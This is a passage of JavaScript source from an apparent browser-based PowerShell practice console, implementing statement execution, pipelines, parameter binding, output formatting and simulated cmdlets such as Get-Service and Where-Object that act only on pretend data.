  Session.prototype.runBlockWith = function (sb, item) {
    var saved = this.vars['_'];
    this.vars['_'] = item;
    try { return this.execBody(sb.body); } finally { this.vars['_'] = saved; }
  };
  Session.prototype.loopGuard = function (n) { if (n > 20000) throw new PSError('The loop ran more than 20,000 times, so the practice console stopped it.'); };
  // Executes a statement and returns its output values (array)
  Session.prototype.execStmtCollect = function (s) {
    var self = this;
    switch (s.t) {
      case 'assign': {
        var val = this.evalPipeValue(s.value);
        if (s.cast) val = this.cast(s.cast, val);
        var tg = s.target;
        if (s.op !== '=') {
          var cur = this.evalExpr(tg);
          val = this.evalBin({ t: 'bin', op: s.op === '+=' ? '+' : '-', l: { t: 'lit', v: cur }, r: { t: 'lit', v: val } });
          if (s.op === '+=' && isArr(cur) && this.simCost) this.simCost(cur.length * 0.00005 + 0.002);
        }
        if (tg.t === 'var') this.setVar(tg.name, val);
        else if (tg.t === 'member') setProp(this.evalExpr(tg.o), tg.dyn ? toStr(this.getVar(tg.dyn)) : tg.name, val);
        else if (tg.t === 'index') {
          var o = this.evalExpr(tg.o), idx = this.evalExpr(tg.i);
          if (o && o.__hash) { o.__data[toStr(idx).toLowerCase()] = val; o.__keys[toStr(idx).toLowerCase()] = toStr(idx); }
          else if (isArr(o)) o[Number(idx) < 0 ? o.length + Number(idx) : Number(idx)] = val;
        } else throw new PSError('That assignment is not supported in the practice console.', 'unsupported');
        return [];
      }
      case 'if': {
        for (var i = 0; i < s.clauses.length; i++) {
          if (truthy(unwrap(this.execPipeline(s.clauses[i].cond)))) return this.execBody(s.clauses[i].body);
        }
        return s.elseBody ? this.execBody(s.elseBody) : [];
      }
      case 'foreach': {
        var coll = flat(this.execPipeline(s.coll)), res = [], count = 0;
        for (var j = 0; j < coll.length; j++) {
          this.loopGuard(++count);
          this.setVar(s.v, coll[j]);
          try { res = res.concat(this.execBody(s.body)); } catch (ex) { if (ex instanceof BreakSignal) { res = res.concat(ex.partial || []); break; } if (ex instanceof ContinueSignal) { res = res.concat(ex.partial || []); continue; } throw ex; }
        }
        return res;
      }
      case 'for': {
        var out = [], c = 0;
        if (s.init) this.execStmtCollect(s.init);
        while (!s.cond || truthy(unwrap(this.execPipeline(s.cond)))) {
          this.loopGuard(++c);
          try { out = out.concat(this.execBody(s.body)); } catch (ex2) { if (ex2 instanceof BreakSignal) { out = out.concat(ex2.partial || []); break; } if (!(ex2 instanceof ContinueSignal)) throw ex2; out = out.concat(ex2.partial || []); }
          if (s.step) this.execStmtCollect(s.step);
        }
        return out;
      }
      case 'while': case 'do': {
        var o2 = [], c2 = 0, first = s.t === 'do';
        for (;;) {
          if (!first) { var cv = truthy(unwrap(this.execPipeline(s.cond))); if (s.until ? cv : !cv) break; }
          first = false;
          this.loopGuard(++c2);
          try { o2 = o2.concat(this.execBody(s.body)); } catch (ex3) { if (ex3 instanceof BreakSignal) { o2 = o2.concat(ex3.partial || []); break; } if (!(ex3 instanceof ContinueSignal)) throw ex3; o2 = o2.concat(ex3.partial || []); }
          if (s.t === 'do') { var cv2 = truthy(unwrap(this.execPipeline(s.cond))); if (s.until ? cv2 : !cv2) break; }
        }
        return o2;
      }
      case 'switch': {
        var items = flat(toArr(this.evalPipeValue(s.value))), outS = [], self2 = this, stop = false;
        for (var si = 0; si < items.length && !stop; si++) {
          var item = items[si], matched = false, skipRest = false;
          for (var ci = 0; ci < s.clauses.length && !skipRest; ci++) {
            var cl = s.clauses[ci], ok;
            if (cl.pat.t === 'sb') ok = truthy(unwrap(this.runBlockWith({ body: cl.pat.body }, item)));
            else {
              var pv = this.evalExpr(cl.pat);
              if (s.flags.wildcard) ok = wildToRe(toStr(pv)).test(toStr(item));
              else if (s.flags.regex) {
                var sm;
                try { sm = new RegExp(toStr(pv), s.flags.casesensitive ? '' : 'i').exec(toStr(item)); } catch (rx) { throw new PSError('That regular expression pattern is not valid: ' + toStr(pv)); }
                ok = !!sm;
                if (sm) { var smh = newHash(); sm.forEach(function (g, gi) { if (g !== undefined) { smh.__data[String(gi)] = g; smh.__keys[String(gi)] = String(gi); } }); if (sm.groups) Object.keys(sm.groups).forEach(function (gn) { if (sm.groups[gn] !== undefined) { smh.__data[gn.toLowerCase()] = sm.groups[gn]; smh.__keys[gn.toLowerCase()] = gn; } }); this.vars['matches'] = smh; }
              }
              else ok = eqVals(item, pv, s.flags.casesensitive);
            }
            if (ok) {
              matched = true;
              try { outS = outS.concat(this.runBlockWith({ body: cl.body }, item)); }
              catch (sx) { if (sx instanceof BreakSignal) { outS = outS.concat(sx.partial || []); stop = true; skipRest = true; } else if (sx instanceof ContinueSignal) { outS = outS.concat(sx.partial || []); skipRest = true; } else throw sx; }
            }
          }
          if (!matched && s.def && !stop) {
            try { outS = outS.concat(this.runBlockWith({ body: s.def }, item)); } catch (dx) { if (dx instanceof BreakSignal || dx instanceof ContinueSignal) outS = outS.concat(dx.partial || []); if (dx instanceof BreakSignal) stop = true; else if (!(dx instanceof ContinueSignal)) throw dx; }
          }
        }
        return outS;
      }
      case 'param': {
        var selfP = this;
        var sbArgs = this._sbArgs; this._sbArgs = null;
        s.params.forEach(function (pp, pi) {
          var val = sbArgs && pi < sbArgs.length ? sbArgs[pi] : (pp.dflt ? selfP.evalExpr(pp.dflt) : (pp.type && /^switch$/i.test(pp.type) ? false : null));
          if (pp.type && !/^switch$/i.test(pp.type) && val !== null) val = selfP.cast(pp.type, val);
          selfP.setVar(pp.name, val);
        });
        return [];
      }
      case 'cmdletbinding': return [];
      case '__script': return this.invokeFunction(s.fn, { name: 'Script', args: [] }, null);
      case 'funcdef': {
        this.functions = this.functions || {};
        this.functions[s.name.toLowerCase()] = s;
        return [];
      }
      case 'throw': {
        var tvv = s.value ? unwrap(this.execPipeline(s.value)) : null;
        if (!s.value) { var curErr = this.getVar('_'); if (curErr && curErr.__type === 'ErrorRecord') tvv = curErr; }
        var tmsg = tvv && tvv.__type === 'ErrorRecord' ? tvv.Exception.Message : (tvv === null ? 'ScriptHalted' : toStr(tvv));
        var te = new PSError(tmsg); te.thrown = true;
        if (tvv && tvv.__type === 'ErrorRecord') te.recorded = tvv;
        throw te;
      }
      case 'try': {
        var outT = [], pending = null;
        try { outT = this.execBody(s.body); }
        catch (ex) {
          if (!(ex instanceof PSError) || ex.kind === 'unsupported') throw ex;
          outT = ex.partial || [];
          var rec = ex.recorded || this.makeErrorRecord(ex.message, { thrown: ex.thrown });
          if (!ex.recorded) { this.vars['error'].unshift(rec); }
          ex.recorded = rec;
          var clause = null;
          for (var ci2 = 0; ci2 < s.catches.length && !clause; ci2++) {
            var cty = s.catches[ci2].types;
            if (!cty.length) clause = s.catches[ci2];
            else if (cty.some(function (ty) { ty = ty.toLowerCase(); var rn = toStr(rec.Exception.GetType).toLowerCase(); return ty.indexOf(rn) >= 0 || /(^|\.)(exception|runtimeexception)$/.test(ty) || /system\.exception/.test(ty); })) clause = s.catches[ci2];
          }
          if (clause) {
            try { outT = outT.concat(this.runBlockWith({ body: clause.body }, rec)); }
            catch (ex2) { pending = ex2; }
          } else pending = ex;
        }
        if (s.fin) outT = outT.concat(this.execBody(s.fin));
        if (pending) { if (pending instanceof PSError) pending.partial = outT.concat(pending.partial && pending !== null ? [] : []); throw pending; }
        return outT;
      }
      case 'break': throw new BreakSignal();
      case 'continue': throw new ContinueSignal();
      case 'return': { var rs = new ReturnSignal(); rs.value = s.value ? this.execPipeline(s.value) : []; throw rs; }
      case 'pipe': return this.execPipeline(s);
    }
    throw new PSError('That statement is not supported in the practice console.', 'unsupported');
  };
  // literal node for computed values
  var _origEval = Session.prototype.evalExpr;
  Session.prototype.evalExpr = function (e) { if (e.t === 'lit') return e.v; return _origEval.call(this, e); };

  Session.prototype.execPipeline = function (p) {
    if (p.t !== 'pipe') return toArr(this.evalExpr(p));
    var input = null, self = this;
    for (var i = 0; i < p.elems.length; i++) {
      var el = p.elems[i];
      if (el.t === 'expr') {
        if (i > 0) throw new PSError('Expressions are only allowed as the first element of a pipeline.');
        var v = this.evalExpr(el.e);
        input = (el.e.t === 'paren' || el.e.t === 'arrsub' || el.e.t === 'var' || el.e.t === 'range' || el.e.t === 'array' || el.e.t === 'sub' || el.e.t === 'member' || el.e.t === 'call' || el.e.t === 'index' || el.e.t === 'static') ? flat(toArr(v)) : (v === null ? [] : [v]);
        if (el.e.t === 'var' && v === null) input = [];
        if (v && v.__hash) input = [v];
      } else if (el.t === 'stmt') {
        input = this.execStmtCollect(el.s);
      } else {
        input = this.runCommand(el, input, i === 0);
      }
    }
    if (p.redirect) {
      var target = this.evalExpr(p.redirect);
      this.writeFile(target, formatValues(this, input).map(function (x) { return x.text; }).join('\r\n') + '\r\n', false);
      return [];
    }
    return input || [];
  };

  // ---- argument binding ----
  function Bound(args, session, aliases) {
    this.named = {}; this.pos = []; this.raw = args;
    var self = this;
    args.forEach(function (a) {
      if (a.name === null) { self.pos.push(a.value); return; }
      var nm = a.name.toLowerCase();
      if (aliases && aliases[nm]) nm = aliases[nm];
      self.named[nm] = a.value;
    });
    this.session = session;
  }
  Bound.prototype.has = function (n) { return this.findKey(n) !== null; };
  Bound.prototype.findKey = function (n) {
    n = n.toLowerCase(); if (this.named[n] !== undefined) return n;
    var keys = Object.keys(this.named);
    for (var i = 0; i < keys.length; i++) if (n.indexOf(keys[i]) === 0 && keys[i].length >= 2) return keys[i]; // allow abbreviations like -Desc
    return null;
  };
  Bound.prototype.get = function (n, posIndex) {
    var k = this.findKey(n);
    if (k !== null) return this.session.evalExpr(this.named[k]);
    if (posIndex !== undefined && this.pos[posIndex] !== undefined) return this.session.evalExpr(this.pos[posIndex]);
    return undefined;
  };
  Bound.prototype.node = function (n, posIndex) {
    var k = this.findKey(n);
    if (k !== null) return this.named[k];
    if (posIndex !== undefined) return this.pos[posIndex];
    return undefined;
  };
  Bound.prototype.sw = function (n) {
    var v = this.get(n);
    if (v === undefined && /^whatif$/i.test(n)) return truthy(this.session.getVar('whatifpreference'));
    return v !== undefined && truthy(v);
  };

  Session.prototype.runCommand = function (el, input, isFirst) {
    var name = el.name, lname = name.toLowerCase(), dotSourced = !!el.dot;
    // dot-sourcing: ". C:\path\script.ps1" runs the script in this scope, so what it defines stays
    if (name === '.' && el.args.length && !el.args[0].name) {
      var dTarget = toStr(this.evalExpr(el.args[0].value));
      el = { name: dTarget, args: el.args.slice(1), dot: true }; name = dTarget; lname = name.toLowerCase(); dotSourced = true;
      if (!/\.ps1$/i.test(name)) {
        if (this.functions && this.functions[lname]) return this.invokeFunction(this.functions[lname], el, input);
        throw new PSError("The term '" + name + "' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and try again.");
      }
    }
    // run a .ps1 from the pretend file system
    if (/\.ps1$/i.test(name)) {
      var nd = this.node(name);
      if (!nd && !/[\\\/]/.test(name)) throw new PSError("The term '" + name + "' is not recognized as the name of a cmdlet, function, script file, or operable program.\nSuggestion: The command " + name + " was not found, but does exist in the current location. PowerShell does not load commands from the current location by default. If you trust this command, instead type: \".\\" + name + "\".");
      if (!nd) throw new PSError("The term '" + name + "' is not recognized as the name of a cmdlet, function, script file, or operable program.");
      if (this.depth > 5) throw new PSError('Scripts are calling each other too deeply.');
      this.depth++;
      // A script run by its path gets its own scope: its variables and functions are gone when it ends.
      // Dot-sourced, it runs in the caller's scope and they stay.
      var keepVars = this.vars, keepFns = this.functions, keepRoot = this.rootVars;
      if (!keepFns) keepFns = this.functions = {};
      if (!dotSourced) { this.vars = Object.create(keepVars); this.functions = Object.create(keepFns); }
      try {
        var prog = new Parser(tokenize(nd.content || '')).parseProgram();
        var lead = 0, sattrs = [];
        while (lead < prog.length && prog[lead].t === 'cmdletbinding') { sattrs = sattrs.concat(prog[lead].attrs); lead++; }
        if (lead < prog.length && prog[lead].t === 'param') {
          var sfn = { t: 'funcdef', name: this.leafOf(nd.path), attrs: sattrs, params: prog[lead].params, body: prog.slice(lead + 1), blocks: null, script: true };
          return this.invokeFunction(sfn, el, input);
        }
        if (el.args.length) { var sv = this.vars; sv['args'] = el.args.map(function (a) { return this.evalExpr(a.value); }, this); }
        return this.runSub(nd.content);
      } catch (ex) { if (ex instanceof ReturnSignal) return (ex.partial || []).concat(ex.value || []); if (ex instanceof ExitSignal) { this.lastExit = ex.code; return ex.partial || []; } throw ex; }
      finally {
        this.depth--;
        if (!dotSourced) {
          var made = this.functions, spath = nd.path; this.scriptDefined = this.scriptDefined || {};
          Object.keys(made).forEach(function (fk) { this.scriptDefined[fk] = spath; }, this);
          this.vars = keepVars; this.functions = keepFns; this.rootVars = keepRoot;
        }
      }
    }
    if (this.functions && this.functions[lname]) return this.invokeFunction(this.functions[lname], el, input);
    if (ALIASES[lname]) { name = ALIASES[lname]; lname = name.toLowerCase(); }
    if (this.functions && this.functions[lname]) return this.invokeFunction(this.functions[lname], el, input);
    var cmd = COMMANDS[lname];
    if (!cmd) {
      if (UNSUPPORTED.indexOf(lname) >= 0 || UNSUPPORTED.indexOf(lname.replace(/\.exe$/, '')) >= 0) throw new PSError(name + " works in real PowerShell, but not in this practice console. Try it on your lab machine.", 'unsupported');
      var ps7 = { 'get-uptime': '(Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime', 'test-json': 'ConvertFrom-Json (it errors if the text isn\'t JSON)', 'get-error': '$Error[0] | Format-List * -Force', 'foreach-object -parallel': 'a plain ForEach-Object' };
      if (ps7[lname]) throw new PSError("The term '" + name + "' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and try again.\n" + name + " only exists in PowerShell 7. In Windows PowerShell 5.1, use " + ps7[lname] + " instead.");
      var hintDot = this.scriptDefined && this.scriptDefined[lname] ? "\n" + name + " was defined inside " + this.scriptDefined[lname] + ", and a script run by its path forgets its functions when it ends. To keep them, dot-source it: . " + this.scriptDefined[lname] : '';
      throw new PSError("The term '" + name + "' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and try again." + hintDot);
    }
    var b = new Bound(el.args, this, cmd.paramAliases);
    if (b.has('EA') && !b.has('ErrorAction')) b.named['erroraction'] = b.named[b.findKey('EA')];
    var ctx = { errorAction: b.has('ErrorAction') ? toStr(b.get('ErrorAction')) : toStr(this.getVar('erroractionpreference') || 'Continue'), errorVariable: b.has('ErrorVariable') ? toStr(b.get('ErrorVariable')).replace(/^\+/, '') : null };
    if (ctx.errorVariable) this.vars[ctx.errorVariable.toLowerCase()] = [];
    var prevCmd = this.currentCmd, prevCtx = this.currentCtx; this.currentCmd = cmd.name; this.currentCtx = ctx;
    var res;
    try { res = cmd.impl.call(this, b, input === null ? null : flat(input), ctx); }
    catch (cex) {
      if (cex instanceof PSError && cex.kind !== 'unsupported' && !cex.recorded && !/^[A-Za-z]+-[A-Za-z]+ : /.test(cex.message) && /^[A-Za-z]+-[A-Za-z]+$/.test(cmd.name) && !/not recognized|practice console|needs /i.test(cex.message)) cex.message = cmd.name + ' : ' + cex.message;
      throw cex;
    }
    finally { this.currentCmd = prevCmd; this.currentCtx = prevCtx; }
    return res === undefined || res === null ? [] : toArr(res);
  };

  // ======================================================================
  //  Output formatting
  // ======================================================================
  var DEFAULT_PROPS = {
    Service: ['Status', 'Name', 'DisplayName'], Process: ['Handles', 'Name', 'Id', 'CPU', 'WorkingSet'], FileInfo: ['Mode', 'LastWriteTime', 'Length', 'Name'],
    DirectoryInfo: ['Mode', 'LastWriteTime', 'Length', 'Name'], Cert: ['Thumbprint', 'Subject'], FileHash: ['Algorithm', 'Hash', 'Path'],
    CommandInfo: ['CommandType', 'Name', 'Version', 'Source'], Alias: ['CommandType', 'Name', 'Version', 'Source'], PSDrive: ['Name', 'Used (GB)', 'Free (GB)', 'Provider', 'Root'],
    EnvVar: ['Name', 'Value'], Verb: ['Verb', 'AliasPrefix', 'Group'], Member: ['Name', 'MemberType', 'Definition'], PolicyScope: ['Scope', 'ExecutionPolicy'],
    OS: ['SystemDirectory', 'Organization', 'BuildNumber', 'RegisteredUser', 'SerialNumber', 'Version'], Disk: ['DeviceID', 'DriveType', 'ProviderName', 'VolumeName', 'Size', 'FreeSpace'],
    TypeInfo: ['IsPublic', 'IsSerial', 'Name', 'BaseType'], Version: ['Major', 'Minor', 'Build', 'Revision'], GroupInfo: ['Count', 'Name', 'Group'], MatchInfo: null,
    ErrorRecord: null, TimeSpan: null, MeasureInfo: null, Principal: null, Identity: null, ScriptBlock: null
  };
  var LIST_TYPES = { TimeSpan: ['Days', 'Hours', 'Minutes', 'Seconds', 'Milliseconds', 'Ticks', 'TotalDays', 'TotalHours', 'TotalMinutes', 'TotalSeconds', 'TotalMilliseconds'],
    MeasureInfo: ['Count', 'Average', 'Sum', 'Maximum', 'Minimum', 'Property'] };

  function cellStr(v) {
    if (v === null || v === undefined) return '';
    if (isArr(v)) return '{' + v.map(cellStr).join(', ') + '}';
    if (isDate(v)) return fmtDate(v);
    if (v && v.__type === 'Version') return v.Major + '.' + v.Minor + '.' + v.Build + '.' + v.Revision;
    if (typeof v === 'number') return numStr(v);
    return toStr(v).replace(/\n/g, ' ');
  }
  function propsFor(o) {
    if (o.__selected) return o.__selected;
    if (o.__type && DEFAULT_PROPS[o.__type]) return DEFAULT_PROPS[o.__type];
    if (o.__type && LIST_TYPES[o.__type]) return LIST_TYPES[o.__type];
    return propKeys(o);
  }
  function displayVal(o, p) {
    if (o.__type === 'Process' && p === 'WorkingSet' && !o.__selected) return Math.round(o.WorkingSet / 1024);
    if (o.__type === 'Alias' && p === 'Name' && !o.__selected && o.DisplayName) return o.DisplayName;
    return getProp(o, p);
  }
  function renderTable(objs, props, opts) {
    opts = opts || {};
    var headers = props.map(function (p) { return (typeof p === 'object') ? p.label : p; });
    if (objs.length && objs[0].__type === 'Process' && !objs[0].__selected) headers = headers.map(function (h) { return h === 'WorkingSet' ? 'WS(K)' : h; });
    var rows = objs.map(function (o) { return props.map(function (p) { return cellStr(typeof p === 'object' ? p.get(o) : displayVal(o, p)); }); });
    var rawRows = objs.map(function (o) { return props.map(function (p) { return typeof p === 'object' ? p.get(o) : displayVal(o, p); }); });
    var numeric = props.map(function (p, ci) { return rows.length > 0 && rawRows.some(function (r) { return typeof r[ci] === 'number'; }) && rawRows.every(function (r) { var v = r[ci]; return v === null || v === undefined || v === '' || typeof v === 'number'; }); });
    var widths = headers.map(function (h, ci) {
      var w = h.length; rows.forEach(function (r) { w = Math.max(w, r[ci].length); });
      var cap = opts.autosize ? 120 : (ci === headers.length - 1 ? 80 : 64);
      return Math.min(w, cap);
    });
    function fit(s, w, right) { if (s.length > w) s = s.substr(0, Math.max(0, w - 3)) + '...'; while (s.length < w) s = right ? ' ' + s : s + ' '; return s; }
    var lines = [];
    lines.push(headers.map(function (h, ci) { return fit(h, widths[ci], numeric[ci]); }).join(' ').replace(/\s+$/, ''));
    lines.push(headers.map(function (h, ci) { var d = new Array(Math.min(h.length, widths[ci]) + 1).join('-'); return fit(d, widths[ci], numeric[ci]); }).join(' ').replace(/\s+$/, ''));
    rows.forEach(function (r) { lines.push(r.map(function (c, ci) { return fit(c, widths[ci], numeric[ci]); }).join(' ').replace(/\s+$/, '')); });
    return lines;
  }
  function renderList(objs, props) {
    var lines = [];
    objs.forEach(function (o) {
      var ps = props || propsFor(o);
      if (ps === null) ps = propKeys(o);
      var w = 0; ps.forEach(function (p) { w = Math.max(w, (typeof p === 'object' ? p.label : p).length); });
      lines.push('');
      ps.forEach(function (p) {
        var label = typeof p === 'object' ? p.label : p;
        var v = typeof p === 'object' ? p.get(o) : getProp(o, p);
        while (label.length < w) label += ' ';
        lines.push(label + ' : ' + cellStr(v));
      });
    });
    lines.push('');
    return lines;
  }
  function formatValues(session, values) {
    var out = [], i = 0;
    values = flat(values);
    while (i < values.length) {
      var v = values[i];
      if (v && v.__formatted) { v.lines.forEach(function (l) { out.push({ text: l, cls: 'out' }); }); i++; continue; }
      if (v && v.__type === 'SecureString') { out.push({ text: 'System.Security.SecureString', cls: 'out' }); i++; continue; }
      if (!isObj(v) || v.__type === 'Typelit') {
        if (v && v.__type === 'Typelit') { out.push({ text: v.Name, cls: 'out' }); i++; continue; }
        if (v !== null && v !== undefined) out.push({ text: toStr(v), cls: 'out' });
        i++; continue;
      }
      if (v.__hash) {
        var keys = Object.keys(v.__data);
        var rows = keys.map(function (k) { return { Name: v.__keys[k], Value: v.__data[k] }; });
        out.push({ text: '', cls: 'out' });
        renderTable(rows, ['Name', 'Value']).forEach(function (l) { out.push({ text: l, cls: 'out' }); });
        out.push({ text: '', cls: 'out' }); i++; continue;
      }
      // group consecutive objects of the same shape
      var sigOf = function (o) { var t = o.__type === 'DirectoryInfo' ? 'FileInfo' : (o.__type || ''); return t + '|' + propsFor(o).map(function (p) { return typeof p === 'object' ? p.label : p; }).join(','); };
      var sig = sigOf(v), j = i, group = [];
      while (j < values.length && isObj(values[j]) && !values[j].__hash && !values[j].__formatted && sigOf(values[j]) === sig) { group.push(values[j]); j++; }
      var props = propsFor(v);
      var lines;
      if (v.__type === 'MatchInfo') lines = group.map(function (m) { return m.__line; });
      else if (v.__type === 'ErrorRecord') lines = group.map(function (m) { return m.__msg; });
      else if (v.__type === 'ScriptBlock') lines = group.map(function () { return '(script block)'; });
      else if (LIST_TYPES[v.__type] || props.length > 4 && !(DEFAULT_PROPS[v.__type])) lines = renderList(group, props);
      else if (v.__type === 'FileInfo' || v.__type === 'DirectoryInfo') {
        lines = []; var k = 0;
        while (k < group.length) {
          var parent = group[k].__parent, sub = [];
          while (k < group.length && group[k].__parent === parent) { sub.push(group[k]); k++; }
          lines.push(''); lines.push('    Directory: ' + parent); lines.push('');
          lines = lines.concat(renderTable(sub, [ 'Mode', { label: 'LastWriteTime', get: function (o) { return fmtDate(o.LastWriteTime, 'M/d/yyyy   h:mm tt'); } },
            { label: 'Length', get: function (o) { return o.__type === 'FileInfo' ? o.Length : ''; } }, 'Name']));
        }
        lines.push('');
      } else if (v.__type === 'Cert') {
        lines = ['', '   PSParentPath: Microsoft.PowerShell.Security\\Certificate::' + (group[0].__codeSigning ? 'CurrentUser' : 'LocalMachine') + '\\My', ''].concat(renderTable(group, props, { autosize: true })).concat(['']);
      } else {
        lines = [''].concat(renderTable(group, props)).concat(['']);
      }
      lines.forEach(function (l) { out.push({ text: l, cls: 'out' }); });
      i = j;
    }
    return out;
  }

  // ======================================================================
  //  Commands
  // ======================================================================
  function def(name, synopsis, impl, extra) {
    var m = /^([A-Za-z]+)-(.+)$/.exec(name);
    var c = { name: name, synopsis: synopsis, impl: impl, verb: m ? m[1] : '', noun: m ? m[2] : name };
    if (extra) for (var k in extra) c[k] = extra[k];
    COMMANDS[name.toLowerCase()] = c;
  }
  function needInput(input, name) { if (input === null) throw new PSError(name + ' needs input from the pipeline. Put a command and | in front of it.'); }
  function sbOf(v, name) { if (!v || v.__type !== 'ScriptBlock') throw new PSError(name + ' needs a script block in { }.'); return v; }
  function selectProps(session, b, posIndex) {
    var raw = b.get('Property', posIndex);
    if (raw === undefined) return null;
    return toArr(raw).map(function (p) {
      if (p && p.__hash) {
        var label = toStr(p.__data['name'] !== undefined ? p.__data['name'] : (p.__data['n'] !== undefined ? p.__data['n'] : p.__data['label'] !== undefined ? p.__data['label'] : p.__data['l']));
        var ex = p.__data['expression'] || p.__data['e'];
        return { label: label, get: function (o) { if (ex && ex.__type === 'ScriptBlock') return unwrap(session.runBlockWith(ex, o)); return getProp(o, toStr(ex)); } };
      }
      if (p && p.__type === 'ScriptBlock') return { label: '', get: function (o) { return unwrap(session.runBlockWith(p, o)); }, sb: true };
      return toStr(p);
    });
  }
  function expandStar(props, objs) {
    var out = [];
    props.forEach(function (p) {
      if (typeof p === 'string' && /[*?]/.test(p)) {
        var re = wildToRe(p), seen = {};
        objs.forEach(function (o) { if (isObj(o)) propKeys(o).forEach(function (k) { if (re.test(k) && !seen[k]) { seen[k] = 1; out.push(k); } }); });
      } else out.push(p);
    });
    return out;
  }

  def('Get-Service', 'Gets the services on the computer.', function (b) {
    var names = b.get('Name', 0), self = this;
    if (names === undefined) return this.services.slice();
    var out = [];
    toArr(names).forEach(function (n) {
      var re = wildToRe(n), m = self.services.filter(function (s) { return re.test(s.Name) || re.test(s.DisplayName) && /[*?]/.test(n); });
      if (!m.length && !/[*?]/.test(n)) self.nonTerm("Get-Service : Cannot find any service with service name '" + n + "'.");
      m.forEach(function (x) { if (out.indexOf(x) < 0) out.push(x); });
    });
    return out;
  }, { examples: ['Get-Service', 'Get-Service -Name Spooler', "Get-Service | Where-Object Status -eq 'Running'"] });

  function svcAction(action, newStatus) {
    return function (b, input) {
      var self = this, targets = input || [], names = b.get('Name', 0);
      if (names !== undefined) targets = targets.concat(toArr(names).map(function (n) { var s = self.services.filter(function (x) { return wildToRe(n).test(x.Name); }); if (!s.length) self.nonTerm("Cannot find any service with service name '" + n + "'."); return s; }));
      targets = flat(targets).filter(function (t) { return t && t.__type === 'Service'; });
      targets.forEach(function (s) {
        if (b.sw('WhatIf')) self.emitText('What if: Performing the operation "' + action + '" on target "' + s.DisplayName + ' (' + s.Name + ')".', 'out');
        else s.Status = newStatus;
      });
      return b.sw('PassThru') ? targets : [];
    };
  }
  def('Stop-Service', 'Stops one or more running services.', svcAction('Stop-Service', 'Stopped'));
  def('Start-Service', 'Starts one or more stopped services.', svcAction('Start-Service', 'Running'));
  def('Restart-Service', 'Stops and then starts one or more services.', svcAction('Restart-Service', 'Running'));

  def('Get-Process', 'Gets the processes that are running on the computer.', function (b) {
    var names = b.get('Name', 0), self = this;
    if (names === undefined) return this.processes.slice();
    var out = [];
    toArr(names).forEach(function (n) { var m = self.processes.filter(function (p) { return wildToRe(n).test(p.Name); }); if (!m.length && !/[*?]/.test(n)) self.nonTerm("Get-Process : Cannot find a process with the name \"" + n + "\"."); out = out.concat(m); });
    return out;
  });
  def('Stop-Process', 'Stops one or more running processes.', function (b, input) {
    var self = this, t = input || [];
    var names = b.get('Name', 0); if (names !== undefined) t = t.concat(this.processes.filter(function (p) { return toArr(names).some(function (n) { return wildToRe(n).test(p.Name); }); }));
    t.forEach(function (p) { if (b.sw('WhatIf')) self.emitText('What if: Performing the operation "Stop-Process" on target "' + p.Name + ' (' + p.Id + ')".'); else self.processes = self.processes.filter(function (x) { return x !== p; }); });
    return [];
  });

  def('Get-Date', 'Gets the current date and time.', function (b) {
    var d = b.has('Date') ? this.cast('datetime', b.get('Date')) : (b.pos[0] ? this.cast('datetime', b.get('x', 0)) : new Date());
    if (b.has('Format')) return fmtDate(d, toStr(b.get('Format')));
    return d;
  }, { examples: ['Get-Date', "Get-Date -Format 'yyyy-MM-dd'", '(Get-Date).AddDays(30)'] });

  def('Write-Output', 'Sends objects to the pipeline.', function (b, input) {
    var vals = []; b.pos.forEach(function (p) { vals.push(this.evalExpr(p)); }, this);
    if (b.has('InputObject')) vals.push(b.get('InputObject'));
    return (input || []).concat(flat(vals));
  });
  def('Write-Host', 'Writes text to the screen.', function (b) {
    var parts = []; b.pos.forEach(function (p) { parts.push(toStr(this.evalExpr(p))); }, this);
    if (b.has('Object')) parts.push(toStr(b.get('Object')));
    var cls = 'out'; if (b.has('ForegroundColor')) cls = 'host-' + toStr(b.get('ForegroundColor')).toLowerCase();
    this.emitText(parts.join(' '), cls); return [];
  });
  def('Write-Warning', 'Writes a warning message.', function (b) { this.warn(toStr(b.get('Message', 0))); return []; });
  def('Write-Verbose', 'Writes extra detail that only shows when you ask for it with -Verbose.', function (b) {
    if (b.sw('Verbose') || /^continue$/i.test(toStr(this.getVar('verbosepreference')))) this.emitText('VERBOSE: ' + toStr(b.get('Message', 0)), 'warn');
    return [];
  });
  def('Write-Debug', 'Writes debugging detail that only shows when you ask for it with -Debug.', function (b) {
    if (b.sw('Debug') || /^(continue|inquire)$/i.test(toStr(this.getVar('debugpreference')))) this.emitText('DEBUG: ' + toStr(b.get('Message', 0)), 'warn');
    return [];
  });
  def('Write-Error', 'Writes an error, without stopping the script (unless -ErrorAction Stop).', function (b, input, ctx) {
    var m = toStr(b.get('Message', 0));
    var who = this.fnStack && this.fnStack.length ? this.fnStack[this.fnStack.length - 1] : 'Write-Error';
    this.nonTerm(who + ' : ' + m, ctx);
    return [];
  });
  def('Clear-Host', 'Clears the screen.', function () { this.out = [{ text: '', cls: 'clear' }]; return []; });
  def('Start-Sleep', 'Waits for a number of seconds.', function () { return []; });
  def('Out-Null', 'Hides the output instead of sending it down the pipeline.', function () { return []; });
  def('Out-Host', 'Sends output to the screen.', function (b, input) { return input; });
  def('Out-String', 'Turns objects into text.', function (b, input) { return formatValues(this, input || []).map(function (l) { return l.text; }).join('\n'); });

  def('Where-Object', 'Selects objects from a collection based on their property values.', function (b, input) {
    needInput(input, 'Where-Object');
    var self = this;
    var fs = b.get('FilterScript', 0);
    if (fs && fs.__type === 'ScriptBlock') return input.filter(function (o) { return truthy(unwrap(self.runBlockWith(fs, o))); });
    // simplified syntax: Where-Object Property -op Value
    var prop = b.pos[0] ? toStr(this.evalExpr(b.pos[0])) : (b.has('Property') ? toStr(b.get('Property')) : null);
    var ops = ['eq','ne','gt','ge','lt','le','like','notlike','match','notmatch','contains','notcontains','in','notin','ceq','cne','clike','cmatch'];
    var opName = null; Object.keys(b.named).forEach(function (k) { if (ops.indexOf(k) >= 0) opName = k; });
    if (!prop) throw new PSError('Where-Object needs a test, like Where-Object Status -eq \'Running\' or Where-Object { $_.Status -eq \'Running\' }.');
    if (!opName) return input.filter(function (o) { return truthy(getProp(o, prop)); });
    var val = this.evalExpr(b.named[opName]);
